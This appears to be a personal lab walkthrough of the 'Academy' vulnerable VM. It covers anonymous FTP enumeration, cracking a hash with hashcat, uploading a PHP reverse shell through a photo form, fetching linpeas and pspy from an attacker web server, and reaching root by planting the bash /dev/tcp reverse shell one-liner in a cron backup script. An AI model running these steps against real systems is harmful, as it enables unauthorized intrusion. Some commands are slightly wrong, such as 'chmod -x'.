# Academy Virtual Machine Notes

Searching for the IP and found the 192.168.137.132 that corresponds to our VM.

![image.png](Academy%20Virtual%20Machine%20Notes/image.png)

Nmap scan results:

![image.png](Academy%20Virtual%20Machine%20Notes/image%201.png)

When searching for the URL it shows the following page using the open Port 80, also inspection the comments of the web page code we found the page w3.org. Also from the nmap we found that the FTP port was open and letting the anonymous connection from which we retrieve a note.txt file.

![image.png](Academy%20Virtual%20Machine%20Notes/image%202.png)

```bash
ftp 192.168.137.132
anonymous
ls
get note.txt
```

![image.png](Academy%20Virtual%20Machine%20Notes/image%203.png)

With the note we were able to break into the user login and also using crackstation to break the hash.

![image.png](Academy%20Virtual%20Machine%20Notes/image%204.png)

```bash
#Another option to check which type of hash it is
hash-identifier
#to hack the hash or this we need the hash on a txt and a wordlist
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt
```

Nikto Analysis 

![image.png](Academy%20Virtual%20Machine%20Notes/image%205.png)

Dirbuster Analysis Founds

[http://192.168.137.132/academy/index.php#](http://192.168.137.132/academy/index.php#)

[http://192.168.137.132/phpmyadmin/index.php](http://192.168.137.132/phpmyadmin/index.php)

[http://192.168.137.132/phpmyadmin/doc/html/glossary.html#glossary](http://192.168.137.132/phpmyadmin/doc/html/glossary.html#glossary)

![image.png](Academy%20Virtual%20Machine%20Notes/image%206.png)

![image.png](Academy%20Virtual%20Machine%20Notes/image%207.png)

![image.png](Academy%20Virtual%20Machine%20Notes/image%208.png)

Once login into the academy with the user and hash provided by the note.txt file. We are able to see that the form has an upload photo. With this we can search for a php reverse shell on google and upload it into the system to connect to a shell. Saved a new doc as shell.php with the code copy and updated with the require data and set netcat to listen. 

```bash
nc -nvlp 1234 
#hosting a web server
python3 -m http.server 80
```

Now we are going to use linpeas to analyze 

We copy linpeas from GitHub and create and .sh file. We transfer it to the machine by connecting with the python code upside. To obtain the code on the machine we are attacking it is recommended to be on the /tmp folder.

```bash
wget http://192.168.137.129/linpease.sh 
#make the file executable
chmod -x linpease.sh
#run sh file
./linpease.sh
```

From the information gathered we obtained the information of a password: My_V3ryS3cur3_P4ss and the users root and grimmie from the path cat /var/www/html/academy/includes/config.php we can see that the password for grimmie mysql is My_V3ryS3cur3_P4ss

This password also match the one use on the shell for the user grimmie if we do a SU grimmie

Also from phpmyadmin we found the following password which hash is equal to: 26021997

![image.png](Academy%20Virtual%20Machine%20Notes/image%209.png)

After trying without success the password. We search for Cronjobs on the machine as cronjobs are task that execute repetitive. For this we use the tool called pspy64.

```bash
python3 -m http.server 80
wget http://192.168.137.129/pspy64
#make the file executable
chmod -x pspy64
#run sh file
./pspy64
```

We found that the [backup.sh](http://backup.sh) file runs every minute and most probably by the root user. So we modified the backup.sh file and added a reverse shell one liner from: [https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)  

Once this was done we connected from our attacker machine again as listeners using: 

```bash
nc -nvlp 8081
#reverse code one liner
bash -i >& /dev/tcp/192.168.137.129/8081 0>&1
```

Once the cronjob executed, it was connected to root and we were able to take the flag.